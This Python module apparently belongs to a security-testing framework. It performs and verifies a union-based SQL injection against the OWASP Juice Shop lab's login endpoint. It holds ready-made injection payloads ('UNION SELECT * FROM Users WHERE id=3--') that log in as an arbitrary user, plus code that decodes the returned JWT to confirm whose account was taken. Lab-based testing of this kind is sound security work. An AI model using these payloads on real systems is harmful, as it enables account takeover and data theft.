"""Union-based SQL injection in Juice Shop's own login form (not DVWA).

New, standalone file (see `sqli_error_based_juice_shop.py`'s docstring for context). This goes
beyond the well-known `' OR 1=1--` login bypass (which only ever returns the *first* matching
row, usually the admin) by proving an attacker can pick an **arbitrary** row via `UNION SELECT`
-- real data exfiltration, not just an auth bypass. Confirmed live before writing this module:

    {"email": "' UNION SELECT * FROM Users WHERE id=3--", "password": "x"}
        -> HTTP 200, the returned JWT decodes to email="bender@juice-sh.op" (id 3, not admin)
    {"email": "' UNION SELECT * FROM Users WHERE id=999999--", "password": "x"}
        -> HTTP 401 (no such id, UNION returns zero rows, login correctly fails)

Signal: the decoded JWT's own `email` claim. The true case names a row that exists and gets
back exactly that row's identity (not merely "a" row); the false case names one that does not
exist and gets nothing -- the only variable between them is the `id` named in `UNION SELECT`,
so the difference proves the attacker's chosen `id` reached the query, not some other variable.
"""

import base64
import json
from dataclasses import replace

from red.adapters.http import HttpResult, HttpTool
from red.lab import JUICE_SHOP
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, VerifiedFinding
from red.verify.oracles.boolean_diff import BooleanDiffOracle

LOGIN_PATH = "/rest/user/login"
TARGET_EMAIL = "bender@juice-sh.op"  # id 3 in the seeded lab dataset
TRUE_EMAIL = "' UNION SELECT * FROM Users WHERE id=3--"
FALSE_EMAIL = "' UNION SELECT * FROM Users WHERE id=999999--"


def _login(http: HttpTool, base_url: str, email: str) -> HttpResult:
    return http.request("POST", base_url.rstrip("/") + LOGIN_PATH, json={"email": email, "password": "x"})


def _decoded_email(result: HttpResult) -> object:
    """The JWT's own `data.email` claim, or None if there is no token / it does not parse."""
    try:
        token = json.loads(result.text)["authentication"]["token"]
        payload = token.split(".")[1]
        payload += "=" * (-len(payload) % 4)
        return json.loads(base64.urlsafe_b64decode(payload))["data"]["email"]
    except (ValueError, KeyError, TypeError, IndexError):
        return None


def judge(true_result: HttpResult, false_result: HttpResult) -> tuple:
    """Pure decision: a test can drive it with fixed responses, no network."""
    return BooleanDiffOracle(
        true_result, false_result, signal=_decoded_email,
        requests=[
            {"method": "POST", "path": LOGIN_PATH, "note": f"email={TRUE_EMAIL!r} (existing id)"},
            {"method": "POST", "path": LOGIN_PATH, "note": f"email={FALSE_EMAIL!r} (nonexistent id)"},
        ],
    ).judge()


def _candidate(url: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title="Union-based SQL injection in Juice Shop's login email field dumps an arbitrary user",
        cwe_id="CWE-89",
        stride_category="Tampering",
        mitre_technique_id="T1190",
        target=url,
        severity="critical",
    )


def run(http: HttpTool, *, base_url: str = JUICE_SHOP) -> VerifiedFinding | None:
    url = base_url.rstrip("/") + LOGIN_PATH
    true_result = _login(http, base_url, TRUE_EMAIL)
    false_result = _login(http, base_url, FALSE_EMAIL)
    verdict, proof = judge(true_result, false_result)
    observed = f"{proof.observed} (expected target email {TARGET_EMAIL!r})"
    proof = replace(proof, observed=observed)
    return keep(_candidate(url), verdict, proof)
